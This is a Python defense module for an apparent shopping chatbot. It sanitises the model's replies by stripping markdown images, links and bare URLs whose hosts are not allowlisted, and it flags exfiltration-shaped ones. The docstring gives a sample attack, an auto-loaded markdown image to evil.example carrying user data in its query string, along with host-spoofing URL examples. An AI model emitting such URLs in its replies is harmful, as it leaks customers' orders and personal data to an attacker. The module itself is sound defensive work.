"""D-LINK-SANITIZER (OWASP LLM02, LLM10): no URL leaves in a reply unless it is ours.

A chat UI that renders markdown fetches `![x](https://evil.example/p?d=<data>)` by
itself, with no click: whatever the model put in that URL (an order, a name, the
canary) reaches the attacker's server log. Links are the one-click version.

Runs on the final reply, after D-DUAL-LLM references are rendered and after
D-OUTPUT-GUARD, so text from documents and refund reasons is covered too.

- Markdown images: removed unless the host is allowlisted (the alt text stays).
- Markdown links, reference definitions, autolinks and bare URLs: off-allowlist
  ones lose the URL, the visible text stays.
- Host check uses the parsed hostname: `https://shopbot.example@evil.example` is
  evil.example, and `shopbot.example.evil.example` is not a subdomain of ours.

An image, or a URL carrying a query string, is the exfiltration shape: it also
raises an alert. Only the host is logged, never the query (it may hold the data).
"""

import re
from dataclasses import dataclass, field
from urllib.parse import urlsplit

from pydantic import BaseModel, ConfigDict, Field

from shopbot.defenses.registry import DefenseRegistry
from shopbot.session import Session

ID = "D-LINK-SANITIZER"

# Target: up to the closing parenthesis, allowing one level of nested parentheses,
# an optional "title" after a space.
_TARGET = r"<?((?:[^()\s<>]|\([^()\s]*\))+)>?(?:\s+(?:\"[^\"]*\"|'[^']*'))?"
_MD_IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*" + _TARGET + r"\s*\)")
_MD_LINK = re.compile(r"\[([^\]]*)\]\(\s*" + _TARGET + r"\s*\)")
_REF_DEF = re.compile(r"^[ \t]*\[([^\]]+)\]:[ \t]*<?(\S+?)>?(?:[ \t]+.*)?$", re.MULTILINE)
_AUTOLINK = re.compile(r"<((?:https?:)?//[^\s<>]+)>", re.IGNORECASE)
_BARE = re.compile(
    r"(?:\bhttps?://|(?<![\w/@.])www\.)(?:[^\s<>()\[\]\"']|\([^\s()]*\))+", re.IGNORECASE
)
_TRAILING = ".,;:!?'\""


class LinkPolicy(BaseModel):
    model_config = ConfigDict(extra="forbid")

    allow_domains: list[str] = Field(default_factory=lambda: ["shopbot.example"])


@dataclass
class Result:
    text: str
    removed: list[str] = field(default_factory=list)  # hosts, for the audit log
    exfil_shaped: bool = False


def host_of(url: str) -> str:
    target = url if re.match(r"^[a-z][a-z0-9+.-]*:|^//", url, re.I) else "//" + url
    try:
        return (urlsplit(target).hostname or "").rstrip(".").lower()
    except ValueError:  # malformed (e.g. bad IPv6 brackets): treat as not ours
        return ""


def is_allowed(url: str, allow: list[str]) -> bool:
    if not re.match(r"^(?:https?:)?//|^www\.", url, re.I):
        return False  # mailto:, data:, relative paths and the like: no reason to emit them
    host = host_of(url)
    return bool(host) and any(host == a or host.endswith("." + a) for a in allow)


def sanitize(text: str, allow: list[str]) -> Result:
    allow = [a.lower().rstrip(".") for a in allow]
    result = Result(text)

    def drop(url: str, image: bool) -> None:
        result.removed.append(host_of(url) or "(no host)")
        if image or urlsplit(url).query:
            result.exfil_shaped = True

    def image(m: re.Match[str]) -> str:
        if is_allowed(m.group(2), allow):
            return m.group(0)
        drop(m.group(2), image=True)
        return f"[imagem removida: {m.group(1)}]" if m.group(1).strip() else "[imagem removida]"

    def link(m: re.Match[str]) -> str:
        if is_allowed(m.group(2), allow):
            return m.group(0)
        drop(m.group(2), image=False)
        return m.group(1)

    def ref_def(m: re.Match[str]) -> str:
        if is_allowed(m.group(2), allow):
            return m.group(0)
        drop(m.group(2), image=False)
        return ""

    def autolink(m: re.Match[str]) -> str:
        if is_allowed(m.group(1), allow):
            return m.group(0)
        drop(m.group(1), image=False)
        return "[link removido]"

    def bare(m: re.Match[str]) -> str:
        url = m.group(0).rstrip(_TRAILING)
        tail = m.group(0)[len(url) :]
        if is_allowed(url, allow):
            return m.group(0)
        drop(url, image=False)
        return "[link removido]" + tail

    text = _MD_IMAGE.sub(image, text)
    text = _MD_LINK.sub(link, text)
    text = _REF_DEF.sub(ref_def, text)
    text = _AUTOLINK.sub(autolink, text)
    result.text = _BARE.sub(bare, text)  # last: allowed markdown targets pass unchanged
    return result


def is_active(defenses: DefenseRegistry, session: Session) -> bool:
    return defenses.is_active(ID, session.mode)


def policy(defenses: DefenseRegistry) -> LinkPolicy:
    return LinkPolicy(**defenses.params_for(ID))
